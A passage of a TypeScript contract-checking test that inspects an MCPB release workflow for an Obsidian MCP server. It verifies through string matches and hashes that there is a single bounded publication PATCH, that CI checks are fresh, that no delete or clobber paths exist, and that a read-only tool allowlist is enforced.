  const finalDirectorySource = 'FINAL_DIR=".mcpb-release-final-$GITHUB_RUN_ID"';
  const publishFieldsSource = 'PUBLISH_FIELDS=(-F draft=false -F "prerelease=$EXPECTED_PRERELEASE")';
  const publishDraftConfirmationSource =
    'if ! confirm_exact_draft_identity "Immediate pre-publication draft confirmation"; then';
  const stableChannelComment = "# The stable-channel guard is deliberately after reserve, tag";
  const finalLocalProjectionBlock = normalizedIndentedBlock(upload, finalLocalProjectionSource, finalDirectorySource);
  const publicationAuthorizationBlock = normalizedIndentedBlock(upload, publishReleaseSource, publishFieldsSource);
  const immediatePublicationAuthorizationBlock = normalizedIndentedBlock(
    upload,
    immediatePublishStateReleaseSource,
    publishDraftConfirmationSource
  );
  const confirmPublicationAuthorizationBlock = normalizedIndentedBlock(
    upload,
    publishDraftConfirmationSource,
    stableChannelComment
  );
  const hasExactFinalLocalProjectionBlock =
    sha256(finalLocalProjectionBlock) === "d4e55047d422b6a37bcedf3e864eccbef8210e5547efdb2913aad567ebd4bb46";
  const hasExactPublicationAuthorizationBlock =
    sha256(publicationAuthorizationBlock) === "76e4fcdf0beed45cb489560f1f904a1f76ed23c39cde0da07c03d4afa1d5f674";
  const hasExactImmediatePublicationAuthorizationBlock =
    sha256(immediatePublicationAuthorizationBlock) ===
    "8b4d3468625685260be550e095dc83c684288487cd6f9447236631d87c71ed3a";
  const hasExactConfirmPublicationAuthorizationBlock =
    sha256(confirmPublicationAuthorizationBlock) === "b214db785590434ba57f016668d0fbea0270b8983e4bbeebc9c4cf7471af671f";
  const publishFieldsBlock =
    'PUBLISH_FIELDS=(-F draft=false -F "prerelease=$EXPECTED_PRERELEASE")\n' +
    `  if [ "\${{ steps.dist_tag.outputs.tag }}" = "latest" ]; then\n` +
    "    PUBLISH_FIELDS+=(-f make_latest=true)\n" +
    "  else\n" +
    "    PUBLISH_FIELDS+=(-f make_latest=false)\n" +
    "  fi";
  const finalIdentitySourceIndex = upload.indexOf(finalAssetIdentitySource);
  const publishReleaseSourceIndex = upload.indexOf(publishReleaseSource, finalIdentitySourceIndex);
  const publishAssetsSourceIndex = upload.indexOf(publishAssetsSource, publishReleaseSourceIndex);
  const publishStateSourceIndex = upload.indexOf(publishStateSource, publishAssetsSourceIndex);
  const publishActionSourceIndex = upload.indexOf(publishActionSource, publishStateSourceIndex);
  const publishIdentitySourceIndex = upload.indexOf(publishAssetIdentitySource, publishActionSourceIndex);
  const publishIdentityGuardIndex = upload.indexOf(publishAssetIdentityGuard, publishIdentitySourceIndex);
  const outerPublishDraftGateIndex = upload.indexOf(publishDraftGate, publishIdentityGuardIndex);
  const publishReserveIndex = upload.indexOf(publishReserve, outerPublishDraftGateIndex);
  const publishTagIndex = upload.indexOf("assert_remote_tag_identity", publishReserveIndex);
  const publishRefreshIndex = upload.indexOf("Immediate pre-publication reconciliation", publishTagIndex);
  const immediatePublishStateReleaseSourceIndex = upload.indexOf(
    immediatePublishStateReleaseSource,
    publishRefreshIndex
  );
  const immediatePublishStateAssetsSourceIndex = upload.indexOf(
    immediatePublishStateAssetsSource,
    immediatePublishStateReleaseSourceIndex
  );
  const immediatePublishActionSourceIndex = upload.indexOf(
    immediatePublishActionSource,
    immediatePublishStateAssetsSourceIndex
  );
  const immediateIdentitySourceIndex = upload.indexOf(immediateAssetIdentitySource, immediatePublishActionSourceIndex);
  const immediateIdentityGuardIndex = upload.indexOf(immediateAssetIdentityGuard, immediateIdentitySourceIndex);
  const innerPublishDraftGateIndex = upload.indexOf(publishDraftGate, immediateIdentityGuardIndex);
  const publishDraftConfirmIndex = upload.indexOf(
    "Immediate pre-publication draft confirmation",
    innerPublishDraftGateIndex
  );
  const publishConfirmStateIndex = upload.indexOf(confirmPublishStateReleaseSource, publishDraftConfirmIndex);
  const publishConfirmStateAssetsSourceIndex = upload.indexOf(
    confirmPublishStateAssetsSource,
    publishConfirmStateIndex
  );
  const publishConfirmActionSourceIndex = upload.indexOf(
    confirmPublishActionSource,
    publishConfirmStateAssetsSourceIndex
  );
  const publishConfirmIdentitySourceIndex = upload.indexOf(confirmAssetIdentitySource, publishConfirmActionSourceIndex);
  const publishConfirmActionGuardIndex = upload.indexOf(publishConfirmActionGuard, publishConfirmIdentitySourceIndex);
  const publishConfirmIdentityGuardIndex = upload.indexOf(publishConfirmIdentityGuard, publishConfirmActionGuardIndex);
  const publishConfirmErrorIndex = upload.indexOf(
    "Final pre-publication snapshot changed before the publication boundary",
    publishConfirmIdentityGuardIndex
  );
  const latestPrewriteIndex = upload.indexOf("if github_latest_read; then", publishConfirmErrorIndex);
  const latestAdvanceIndex = upload.indexOf(
    `"$VERSION" "$CURRENT_LATEST_VERSION" "\${{ steps.dist_tag.outputs.tag }}"`,
    latestPrewriteIndex
  );
  const patchPrefix = 'PUBLISHED_RELEASE=$("$TIMEOUT_BIN" --kill-after=10s 120s "$GH_BIN" api --method PATCH \\';
  const patchTarget = `"repos/\${{ github.repository }}/releases/$RELEASE_ID" "\${PUBLISH_FIELDS[@]}")`;
  const patchIndex = upload.indexOf(patchPrefix, latestAdvanceIndex);
  const patchTargetIndex = upload.indexOf(patchTarget, patchIndex);
  const publishRecoveryIndex = upload.indexOf("for (( publish_attempt=1; publish_attempt<=12;", patchIndex);
  const postProjectionIndex = upload.indexOf("POST_ASSET_IDENTITY", publishRecoveryIndex);
  const latestLoopIndex = upload.indexOf("for (( latest_attempt=1; latest_attempt<=12;", postProjectionIndex);
  const latestConvergenceIndex = upload.indexOf(
    '[ "$LATEST_TAG" = "$TAG" ] && [ "$LATEST_ID" = "$RELEASE_ID" ]',
    latestLoopIndex
  );
  const latestFailureIndex = upload.indexOf("did not become GitHub's latest release", latestConvergenceIndex);
  const finalTagIndex = upload.indexOf("assert_remote_tag_identity", latestFailureIndex);
  const immediateReuseIndex = upload.indexOf('elif [ "$FINAL_ACTION" = "reuse_published" ]; then', patchTargetIndex);
  const immediateReuseTagIndex = upload.indexOf("assert_remote_tag_identity", immediateReuseIndex);
  const outerReuseIndex = upload.indexOf('elif [ "$FINAL_ACTION" = "reuse_published" ]; then', immediateReuseTagIndex);
  const outerReuseTagIndex = upload.indexOf("assert_remote_tag_identity", outerReuseIndex);
  if (
    mutationMatchCount(upload, "--method PATCH") !== 1 ||
    mutationMatchCount(upload, patchPrefix) !== 1 ||
    mutationMatchCount(upload, patchTarget) !== 1 ||
    mutationMatchCount(upload, publishFieldsBlock) !== 1 ||
    mutationMatchCount(upload, "PUBLISH_FIELDS=(") !== 1 ||
    mutationMatchCount(upload, "PUBLISH_FIELDS+=(") !== 2 ||
    mutationMatchCount(upload, "PUBLISH_FIELDS+=(-f make_latest=true)") !== 1 ||
    mutationMatchCount(upload, "PUBLISH_FIELDS+=(-f make_latest=false)") !== 1 ||
    mutationMatchCount(upload, finalAssetIdentitySource) !== 1 ||
    mutationMatchCount(upload, publishReleaseSource) !== 1 ||
    mutationMatchCount(upload, publishAssetsSource) !== 1 ||
    mutationMatchCount(upload, publishStateSource) !== 1 ||
    mutationMatchCount(upload, publishActionSource) !== 1 ||
    mutationMatchCount(upload, publishAssetIdentitySource) !== 1 ||
    mutationMatchCount(upload, immediatePublishStateReleaseSource) !== 1 ||
    mutationMatchCount(upload, immediatePublishStateAssetsSource) !== 1 ||
    mutationMatchCount(upload, immediatePublishActionSource) !== 1 ||
    mutationMatchCount(upload, immediateAssetIdentitySource) !== 1 ||
    mutationMatchCount(upload, confirmPublishStateReleaseSource) !== 1 ||
    mutationMatchCount(upload, confirmPublishStateAssetsSource) !== 1 ||
    mutationMatchCount(upload, confirmPublishActionSource) !== 1 ||
    mutationMatchCount(upload, confirmAssetIdentitySource) !== 1 ||
    mutationMatchCount(upload, publishAssetIdentityGuard) !== 1 ||
    mutationMatchCount(upload, immediateAssetIdentityGuard) !== 1 ||
    mutationMatchCount(upload, publishConfirmActionGuard) !== 1 ||
    mutationMatchCount(upload, publishConfirmIdentityGuard) !== 1 ||
    mutationMatchCount(upload, publishDraftGate) !== 2 ||
    !hasExactPublicationAuthorizationBlock ||
    !hasExactImmediatePublicationAuthorizationBlock ||
    !hasExactConfirmPublicationAuthorizationBlock ||
    assignmentLineCount(upload, "FINAL_ASSET_IDENTITY") !== 1 ||
    assignmentLineCount(upload, "PUBLISH_RELEASE") !== 1 ||
    assignmentLineCount(upload, "PUBLISH_ASSETS") !== 1 ||
    assignmentLineCount(upload, "PUBLISH_STATE") !== 1 ||
    assignmentLineCount(upload, "FINAL_ACTION") !== 3 ||
    assignmentLineCount(upload, "PUBLISH_ASSET_IDENTITY") !== 1 ||
    assignmentLineCount(upload, "IMMEDIATE_PUBLISH_STATE") !== 1 ||
    assignmentLineCount(upload, "IMMEDIATE_ASSET_IDENTITY") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_PUBLISH_STATE") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_PUBLISH_ACTION") !== 1 ||
    assignmentLineCount(upload, "CONFIRM_ASSET_IDENTITY") !== 1 ||
    !upload.includes("PATCH_EXIT=$?") ||
    !upload.includes("without repeating PATCH") ||
    !upload.includes(
      `if ! EXACT_RELEASE=$(gh_read api "repos/\${{ github.repository }}/releases/$RELEASE_ID"); then`
    ) ||
    !upload.includes("for (( published_list_attempt=1; published_list_attempt<=12;") ||
    !upload.includes("for (( post_publish_asset_attempt=1; post_publish_asset_attempt<=12;") ||
    !upload.includes("IMMEDIATE_ASSET_IDENTITY") ||
    !upload.includes("Recovered an externally completed exact publication before repeating PATCH") ||
    !upload.includes('[ "$LATEST_TAG" = "$TAG" ] && [ "$LATEST_ID" = "$RELEASE_ID" ]') ||
    !upload.includes(`"$VERSION" "$CURRENT_LATEST_VERSION" "\${{ steps.dist_tag.outputs.tag }}"`) ||
    finalIdentitySourceIndex < 0 ||
    publishReleaseSourceIndex <= finalIdentitySourceIndex ||
    publishAssetsSourceIndex <= publishReleaseSourceIndex ||
    publishStateSourceIndex <= publishAssetsSourceIndex ||
    publishActionSourceIndex <= publishStateSourceIndex ||
    publishIdentitySourceIndex <= publishActionSourceIndex ||
    publishIdentityGuardIndex <= publishIdentitySourceIndex ||
    outerPublishDraftGateIndex <= publishIdentityGuardIndex ||
    publishReserveIndex <= outerPublishDraftGateIndex ||
    publishTagIndex <= publishReserveIndex ||
    publishRefreshIndex <= publishTagIndex ||
    immediatePublishStateReleaseSourceIndex <= publishRefreshIndex ||
    immediatePublishStateAssetsSourceIndex <= immediatePublishStateReleaseSourceIndex ||
    immediatePublishActionSourceIndex <= immediatePublishStateAssetsSourceIndex ||
    immediateIdentitySourceIndex <= immediatePublishActionSourceIndex ||
    immediateIdentityGuardIndex <= immediateIdentitySourceIndex ||
    innerPublishDraftGateIndex <= immediateIdentityGuardIndex ||
    innerPublishDraftGateIndex <= outerPublishDraftGateIndex ||
    publishDraftConfirmIndex <= innerPublishDraftGateIndex ||
    publishConfirmStateIndex <= publishDraftConfirmIndex ||
    publishConfirmStateAssetsSourceIndex <= publishConfirmStateIndex ||
    publishConfirmActionSourceIndex <= publishConfirmStateAssetsSourceIndex ||
    publishConfirmIdentitySourceIndex <= publishConfirmActionSourceIndex ||
    publishConfirmActionGuardIndex <= publishConfirmIdentitySourceIndex ||
    publishConfirmIdentityGuardIndex <= publishConfirmActionGuardIndex ||
    upload
      .slice(publishConfirmActionGuardIndex + publishConfirmActionGuard.length, publishConfirmIdentityGuardIndex)
      .trim() !== "\\" ||
    publishConfirmErrorIndex <= publishConfirmIdentityGuardIndex ||
    latestPrewriteIndex <= publishConfirmErrorIndex ||
    latestAdvanceIndex <= latestPrewriteIndex ||
    patchIndex <= latestAdvanceIndex ||
    patchTargetIndex <= patchIndex ||
    upload.slice(patchIndex + patchPrefix.length, patchTargetIndex).trim().length !== 0 ||
    immediateReuseIndex <= patchTargetIndex ||
    immediateReuseTagIndex <= immediateReuseIndex ||
    outerReuseIndex <= immediateReuseTagIndex ||
    outerReuseTagIndex <= outerReuseIndex ||
    outerReuseTagIndex >= publishRecoveryIndex ||
    publishRecoveryIndex <= patchIndex ||
    postProjectionIndex <= publishRecoveryIndex ||
    latestLoopIndex <= postProjectionIndex ||
    latestConvergenceIndex <= latestLoopIndex ||
    latestFailureIndex <= latestConvergenceIndex ||
    finalTagIndex <= latestFailureIndex
  ) {
    problems.push("release publication must be one bounded PATCH followed by exact-ID convergence without replay");
  }
  // The gate proves the exact required CI checks once, long before this transaction. A re-run of a
  // required job after that proof must never reach the single PATCH, so the exact ci.yml main-push
  // readiness is re-read and re-evaluated twice at the publication boundary: once after the final
  // snapshot confirmation and before the stable-channel guard, and once more after that guard, where
  // the second evaluation is the last remote read before PATCH.
  const freshChecksDefinition = "require_fresh_required_checks() {";
  const freshChecksCall = "\n    require_fresh_required_checks\n";
  const freshChecksFinalCall = "    require_fresh_required_checks\n    PATCH_EXIT=0\n";
  const freshChecksDefinitionIndex = upload.indexOf(freshChecksDefinition);
  const freshChecksCallIndex = upload.indexOf(freshChecksCall);
  const freshChecksFinalCallIndex = upload.indexOf(freshChecksFinalCall, latestAdvanceIndex);
  const freshChecksStableIndex = upload.indexOf(stableChannelComment, publishConfirmErrorIndex);
  const freshChecksBlock = boundedBlock(upload, freshChecksDefinition, "\n}\n");
  const freshChecksEvaluatorCall = '"$RELEASE_EVALUATOR" checks "$SOURCE_SHA"';
  const freshChecksRunsEndpoint =
    "actions/workflows/ci.yml/runs?branch=main&event=push&head_sha=$SOURCE_SHA&per_page=100";
  const freshChecksJobsEndpoint = "actions/runs/$FRESH_WORKFLOW_RUN_ID/jobs?filter=all&per_page=100";
  if (
    mutationMatchCount(upload, freshChecksDefinition) !== 1 ||
    mutationMatchCount(upload, "require_fresh_required_checks") !== 3 ||
    (upload.match(/^[ \t]*require_fresh_required_checks[ \t]*$/gmu) ?? []).length !== 2 ||
    mutationMatchCount(upload, freshChecksFinalCall) !== 1 ||
    freshChecksDefinitionIndex < 0 ||
    freshChecksCallIndex < 0 ||
    freshChecksCallIndex <= freshChecksDefinitionIndex ||
    freshChecksCallIndex <= publishConfirmErrorIndex ||
    freshChecksStableIndex < 0 ||
    freshChecksCallIndex >= freshChecksStableIndex ||
    freshChecksCallIndex >= patchIndex ||
    freshChecksFinalCallIndex <= latestAdvanceIndex ||
    freshChecksFinalCallIndex >= patchIndex ||
    mutationMatchCount(freshChecksBlock, freshChecksEvaluatorCall) !== 1 ||
    !freshChecksBlock.includes(freshChecksRunsEndpoint) ||
    !freshChecksBlock.includes(freshChecksJobsEndpoint) ||
    sha256(freshChecksBlock) !== "37d81864452afc780353cdc403d34f456a218a786f08412f817188596fcc684f"
  ) {
    problems.push("publication must re-evaluate the exact required CI checks immediately before the single PATCH");
  }
  if (
    mutationMatchCount(upload, releaseStatePayload) !== 12 ||
    mutationMatchCount(upload, metadataProjection) !== 3 ||
    !hasExactPrewriteAuthorizationBlock ||
    !hasExactConfirmAuthorizationBlock ||
    !hasExactFinalLocalProjectionBlock ||
    !hasExactPublicationAuthorizationBlock ||
    !hasExactImmediatePublicationAuthorizationBlock ||
    !hasExactConfirmPublicationAuthorizationBlock
  ) {
    problems.push("release authorization snapshots must preserve their exact state and metadata projections");
  }
  const releaseStatePayloadShim = [
    "jq() {",
    '[ "$#" -eq 8 ] && [ "$1" = "-n" ] && [ "$2" = "--argjson" ] && [ "$3" = "release" ] &&',
    '[ "$5" = "--argjson" ] && [ "$6" = "assets" ]; then',
    "--rawfile enquire_release <(printf '%s' \"$4\")",
    "--rawfile enquire_assets <(printf '%s' \"$7\")",
    "'($enquire_release | fromjson) as $release | ($enquire_assets | fromjson) as $assets | '\"$8\"",
    'command jq "$@"'
  ];
  if (
    releaseStatePayloadShim.some((needle) => mutationMatchCount(upload, needle) !== 1) ||
    mutationMatchCount(upload, '$(jq -n --argjson release "') !== 12 ||
    mutationMatchCount(upload, '--argjson release "') !== 12
  ) {
    problems.push("release-state payloads must reach jq through pipes, never an exec'd argv");
  }
  if (
    mutationMatchCount(upload, projection) !== 5 ||
    mutationMatchCount(
      upload,
      splitJobs === null
        ? "node scripts/check-release-integrity.mjs visibility"
        : 'node "$RELEASE_EVALUATOR" visibility'
    ) !== 2 ||
    !upload.includes('[ "$PUBLISH_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY" ]') ||
    !upload.includes('[ "$POST_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY" ]') ||
    !upload.includes("download_exact_release_asset()") ||
    !upload.includes('cmp -s "$local_asset" "$attempt_asset"') ||
    !upload.includes('[ "$FINAL_LOCAL_PROJECTION" != "$LOCAL_ASSET_PROJECTION" ]')
  ) {
    problems.push("the exact six-asset identity and bytes must remain frozen across publication");
  }
  const allRunBodies = splitJobs === null ? steps.map(runBody).concat(upload).join("\n") : [prepare, upload].join("\n");
  const explicitWriteMethods =
    allRunBodies.match(/(?:(?:--method|--request)(?:=|\s+)|-X\s*)(?:POST|PATCH|PUT|DELETE)\b/giu) ?? [];
  const ghApiSurfaceLines = allRunBodies
    .split("\n")
    .map((line) => line.trim())
    .filter((line) => /\bgh\s+api\b|"?\$GH_BIN"?\s+api\b/u.test(line));
  const allowedGhApiMessages = new Set([
    'echo "::error::gh_read accepts read-only gh api calls" >&2',
    'echo "::error::gh_read rejects mutation-capable gh api arguments" >&2'
  ]);
  const directGhApiLines = ghApiSurfaceLines.filter((line) => !allowedGhApiMessages.has(line));
  const hasForbiddenReleaseCli = /(?:"?\$(?:GH_BIN|\{GH_BIN\})"?|\bgh)\s+release\s+(?:delete|edit|upload)\b/iu.test(
    allRunBodies
  );
  if (
    explicitWriteMethods.length !== 2 ||
    mutationMatchCount(allRunBodies, "--request POST") !== 1 ||
    mutationMatchCount(allRunBodies, "--method PATCH") !== 1 ||
    mutationMatchCount(allRunBodies, '"$GH_BIN" api --method PATCH') !== 1 ||
    ghApiSurfaceLines.length !== (splitJobs === null ? 15 : 5) ||
    directGhApiLines.length !== 1 ||
    !directGhApiLines[0]?.startsWith(
      'PUBLISHED_RELEASE=$("$TIMEOUT_BIN" --kill-after=10s 120s "$GH_BIN" api --method PATCH'
    ) ||
    mutationMatchCount(allRunBodies, 'release create "$TAG"') !== 1 ||
    /(?:--method|-X|--request)(?:=|\s+)(?:DELETE|PUT)\b/iu.test(allRunBodies) ||
    hasForbiddenReleaseCli ||
    allRunBodies.includes("delete-asset") ||
    allRunBodies.includes("--clobber") ||
    /(?:^|\s)(?:--insecure|-k|--resolve|--connect-to|--unix-socket|--abstract-unix-socket)(?:\s|=|$)/mu.test(
      uploadCurlBody
    ) ||
    mutationMatchCount(uploadCurlBody, '--data-binary "@$LOCAL_ASSET"') !== 1 ||
    (uploadCurlBody.match(/https?:\/\//gu) ?? []).length !== 0 ||
    mutationMatchCount(uploadCurlBody, uploadTarget) !== 1 ||
    /--retry\s+[1-9]/u.test(upload)
  ) {
    problems.push("GitHub Release recovery must expose no delete, clobber, or transport-replay path");
  }
  return problems;
}

const BASIC_MCPB_TOOLS = [
  "obsidian_frontmatter_get",
  "obsidian_frontmatter_search",
  "obsidian_get_backlinks",
  "obsidian_get_outbound_links",
  "obsidian_get_recent_edits",
  "obsidian_list_notes",
  "obsidian_list_tags",
  "obsidian_read_note",
  "obsidian_resolve_wikilink",
  "obsidian_search",
  "obsidian_search_text",
  "obsidian_stale_notes",
  "obsidian_stats"
].sort();

const MCPB_HYBRID_POSITIVE_ASSERTION =
  'expected: /"signals_used":\\s*\\[\\s*"tfidf"\\s*\\][\\s\\S]*"path":\\s*"Projects\\/Hermes\\.md"/';
const MCPB_HYBRID_ABSENT_QUERY = 'arguments: { query: "MCPB-definitely-absent-search-sentinel", limit: 5 }';
const MCPB_HYBRID_NEGATIVE_ASSERTION =
  'assert.match(noMatchText, /"matches":\\s*\\[\\s*\\]/, "obsidian_search: absent-token query returned matches")';
const MCPB_HYBRID_FALSE_HIT_ASSERTION =
  '!noMatchText.includes("Projects/Hermes.md"), "obsidian_search: negative control leaked a false hit"';
const MCPB_ACTIONS_ARTIFACT_DOWNLOAD =
  '          gh_read api -H "Accept: application/vnd.github+json" \\\n' +
  `            "repos/\${{ github.repository }}/actions/artifacts/$PINNED_ARTIFACT_ID/zip" > "$CANDIDATE_ZIP"`;
const MCPB_RELEASE_VISIBILITY_POLL =
  "          for (( release_attempt=1; release_attempt<=12; release_attempt++ )); do";
const MCPB_RELEASE_VISIBILITY_REFRESH = "            if ! RELEASE_PAGES=$(gh_read api --paginate --slurp";
const MCPB_RELEASE_VISIBILITY_POLL_WITH_REFRESH = `${MCPB_RELEASE_VISIBILITY_POLL}\n${MCPB_RELEASE_VISIBILITY_REFRESH}`;
const MCPB_RELEASE_VISIBILITY_DUPLICATE_GUARD =
  '            if [ "$RELEASE_COUNT" -gt 1 ]; then\n' +
  '              echo "::error::Asset phase found duplicate draft/published releases for $TAG"\n' +
  "              exit 1\n" +
  "            fi";
const MCPB_RELEASE_VISIBILITY_TIMEOUT_GUARD =
  '            if [ "$release_attempt" -eq 12 ]; then\n' +
  '              echo "::error::Release $TAG did not become visible after 12 bounded checks"\n' +
  "              exit 1\n" +
  "            fi";
const MCPB_RELEASE_VISIBILITY_WAIT =
  '            echo "::warning::Release $TAG is not visible yet (attempt $release_attempt/12); retrying in 5s"\n' +
  "            sleep 5";
const MCPB_PREFLIGHT_ASSET_COMPARE =
  '            if ! cmp -s "$LOCAL_ASSET" "$PREFLIGHT_DIR/$NAME"; then\n' +
  '              echo "::error::Existing release asset $NAME differs before npm publication"\n' +
  "              exit 1\n" +
  "            fi";
const NPM_PROVENANCE_CONTRACT_PROBLEM =
  "npm provenance must bind the tag-push context before the sole publish " +
  "and verify two exact attestations without credentials";
const MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM =
  "stable MCP Registry publication must bind exact source manifests, one pinned publisher write, and bounded readback";
const NPM_PROVENANCE_STEP_NAME = "Verify exact npm provenance without credentials";

function legacyMcpbContractProblems(inputs: {
  manifest: string;
  cli: string;
  cliHelp: string;
  server: string;
  build: string;
  consumer: string;
  docsApi: string;
  entrypoint: string;
  integrity: string;
  npmArtifact: string;
  packageLock: string;
  packageJson: string;
  release: string;
  releaseTransaction: string;
  versionCheck: string;
  versionSync: string;
}): string[] {
  const problems: string[] = [];
  let manifest: Record<string, unknown>;
  let lock: Record<string, unknown>;
  let pkg: Record<string, unknown>;
  let releaseSteps: Array<Record<string, unknown>>;
  let releaseTransactionFixture: string;
  try {
    manifest = JSON.parse(inputs.manifest) as Record<string, unknown>;
    lock = JSON.parse(inputs.packageLock) as Record<string, unknown>;
    pkg = JSON.parse(inputs.packageJson) as Record<string, unknown>;
    const releaseDocument = yamlRecord(load(inputs.release));
    const releaseJob = yamlRecord(yamlRecord(releaseDocument?.jobs)?.publish);
    releaseSteps = yamlSteps(releaseJob ?? {});
    releaseTransactionFixture = releaseTransactionFixtureBody(releaseDocument);
  } catch {
    return ["MCPB manifest/package metadata and release workflow must parse"];
  }
  const server = yamlRecord(manifest.server);
  const config = yamlRecord(server?.mcp_config);
  const compatibility = yamlRecord(manifest.compatibility);
  const runtimes = yamlRecord(compatibility?.runtimes);
  const userConfig = yamlRecord(yamlRecord(manifest.user_config)?.vault);
  const toolNames = Array.isArray(manifest.tools)
    ? manifest.tools
        .map(yamlRecord)
        .map((entry) => entry?.name)
        .filter((name): name is string => typeof name === "string")
        .sort()
    : [];
  const args = Array.isArray(config?.args) ? config.args.filter((arg): arg is string => typeof arg === "string") : [];
  if (
    manifest.manifest_version !== "0.3" ||
    !String(manifest.$schema ?? "").includes("70fe3b34cd6dff1b3bba046638edc72a6467a4fb") ||
    manifest.version !== pkg.version ||
    server?.type !== "node" ||
    server.entry_point !== "server/dist/index.js" ||
    config?.command !== "node" ||
    runtimes?.node !== ">=22.13.0" ||
    JSON.stringify(compatibility?.platforms) !== JSON.stringify(["darwin", "win32", "linux"]) ||
    userConfig?.type !== "directory" ||
    userConfig.required !== true ||
    userConfig.multiple !== false
  ) {
    problems.push("MCPB v0.3 identity, entrypoint, vault permission, or runtime floor drifted");
  }
  const releaseStateSteps = [
    "Download exact CI-gated Basic MCPB release asset",
    "Re-verify exact CI-gated Basic MCPB release asset",
    "Resolve npm dist-tag from version",
    "Prepare deterministic Basic release records",
    "Materialize bounded GitHub Release body",
    "Preflight existing GitHub release and every Basic asset before npm",
    "Publish with provenance or verify an exact prior publication",
    NPM_PROVENANCE_STEP_NAME,
    "Prepare draft GitHub Release",
    "Upload Basic MCPB asset, checksum, and provenance",
    MCP_REGISTRY_STEP_NAME
  ];
  const releaseStateIndices = releaseStateSteps.map((name) => releaseSteps.findIndex((step) => step.name === name));
  if (
    releaseStateIndices.some((index) => index < 0) ||
    releaseStateIndices.some((index, position) => position > 0 && index <= (releaseStateIndices[position - 1] ?? -1))
  ) {
    problems.push(
      "release state machine must preflight all deterministic assets before npm, then draft/upload/publish"
    );
  }
  if (
    JSON.stringify(toolNames) !== JSON.stringify(BASIC_MCPB_TOOLS) ||
    JSON.stringify(manifest.prompts) !== "[]" ||
    manifest.tools_generated !== false ||
    manifest.prompts_generated !== false
  ) {
    problems.push("MCPB Basic must expose exactly 13 approved read-only tools and zero prompts");
  }
  const expectedPrefix = [
    `\${__dirname}/server/dist/index.js`,
    "serve",
    "--vault",
    `\${user_config.vault}`,
    "--no-prompts",
    "--no-embedding-index",
    "--diagnostic-search-tools",
    "--enabled-tools"
  ];
  if (
    JSON.stringify(args.slice(0, expectedPrefix.length)) !== JSON.stringify(expectedPrefix) ||
    JSON.stringify(args.slice(expectedPrefix.length).sort()) !== JSON.stringify(BASIC_MCPB_TOOLS) ||
    args.some((arg) => /--enable-write|--feedback-weight|--watch|--persistent-index|--include-pdfs/.test(arg))
  ) {
    problems.push("MCPB launch args must be the exact fail-closed Basic allowlist");
  }
  if (
    (inputs.cli.match(/\.option\("--no-prompts", PROMPTS_HELP\)/g) ?? []).length !== 2 ||
    (inputs.cli.match(/\.option\("--no-embedding-index", EMBEDDING_INDEX_HELP\)/g) ?? []).length !== 2 ||
    !inputs.cliHelp.includes("export const PROMPTS_HELP") ||
    !inputs.cliHelp.includes("export const EMBEDDING_INDEX_HELP") ||
    !inputs.server.includes("if (opts.prompts !== false) registerPrompts(server);") ||
    !inputs.server.includes("const embeddingIndexEnabled = opts.embeddingIndex !== false") ||
    !inputs.server.includes("opts.embeddingIndex === false") ||
    !inputs.docsApi.includes("| `--no-prompts`") ||
    !inputs.docsApi.includes("| `--no-embedding-index`")
  ) {
    problems.push("Basic isolation flags must be shared by stdio/HTTP, documented, and preserve full defaults");
  }
  const devDependencies = yamlRecord(pkg.devDependencies);
  if (devDependencies?.["@anthropic-ai/mcpb"] !== "2.1.2" || devDependencies?.fflate !== "0.8.3") {
    problems.push("MCPB packer and archive verifier dependencies must be exact-pinned");
  }
  const overrides = yamlRecord(pkg.overrides);
  const lockPackages = yamlRecord(lock.packages);
  const lockedTmp = yamlRecord(lockPackages?.["node_modules/tmp"]);
  if (overrides?.tmp !== "0.2.7" || lockedTmp?.version !== "0.2.7" || lockPackages?.["node_modules/os-tmpdir"]) {
    problems.push("MCPB dev graph must override tmp to patched 0.2.7 without the orphaned legacy helper");
  }
  const scripts = yamlRecord(pkg.scripts);
  if (
    !inputs.versionCheck.includes('sources.get("mcpb/manifest.json")') ||
    !inputs.versionCheck.includes('surfaces["mcpb/manifest.json:version"] = ownValue') ||
    !inputs.versionSync.includes('const mcpbInput = input("mcpb/manifest.json")') ||
    !inputs.versionSync.includes('requireSpan(mcpbParsed, "/version"') ||
    !inputs.versionSync.includes('["mcpb/manifest.json", mcpbOutput]') ||
    !String(scripts?.version ?? "").includes("server.json mcpb/manifest.json")
  ) {
    problems.push("version lifecycle must synchronize and stage all eight published version surfaces");
  }
  if (
    !inputs.build.includes('export const MCPB_PACKER_VERSION = "2.1.2"') ||
    !inputs.build.includes('export const MCPB_SPEC_COMMIT = "70fe3b34cd6dff1b3bba046638edc72a6467a4fb"') ||
    !inputs.build.includes('"--omit=dev"') ||
    !inputs.build.includes('"--omit=optional"') ||
    !inputs.build.includes('"--ignore-scripts"') ||
    !inputs.build.includes('"--no-bin-links"') ||
    !inputs.build.includes("content-manifest.json") ||
    !inputs.build.includes("inventoryPackedArchive(DRAFT_ARTIFACT)") ||
    !inputs.build.includes('[packerCli, "pack", STAGE, DRAFT_ARTIFACT]') ||
    !inputs.build.includes("archive bytes include upstream pack-time mtime") ||
    !inputs.build.includes('[packerCli, "pack", STAGE, artifact]') ||
    !inputs.build.includes('writeFileSync(path.join(STAGE, "sbom.cdx.json")') ||
    !inputs.build.includes('writeFileSync(path.join(STAGE, "third-party-licenses.json")') ||
    !inputs.build.includes("scanInstalledPackages") ||
    !inputs.build.includes("resolveRequiredDependencyRefs") ||
    !inputs.build.includes("nativeBinaryReason") ||
    !inputs.build.includes("STAGE_OWNER_CONTENT") ||
    !inputs.build.includes("lstatSync") ||
    !inputs.build.includes("MCPB staging target already exists; refusing recursive cleanup") ||
    !inputs.build.includes("MCPB output already exists; refusing overwrite") ||
    !inputs.build.includes("portableArchivePath") ||
    (!inputs.build.includes("Windows-reserved") && !inputs.build.includes("non-portable archive path")) ||
    !inputs.build.includes('"@hono/node-server": pkg.overrides?.["@hono/node-server"]') ||
    !inputs.build.includes("hono: pkg.overrides?.hono")
  ) {
    problems.push(
      "MCPB builder must pin upstream, omit unsafe feature deps, two-pass inventory official bytes, ship transparency records, and guard owned cleanup"
    );
  }
  if (
    !inputs.consumer.includes('from "@modelcontextprotocol/client"') ||
    !inputs.consumer.includes('from "@modelcontextprotocol/client/stdio"') ||
    !inputs.consumer.includes('resource.uri === "obsidian://vault/info"') ||
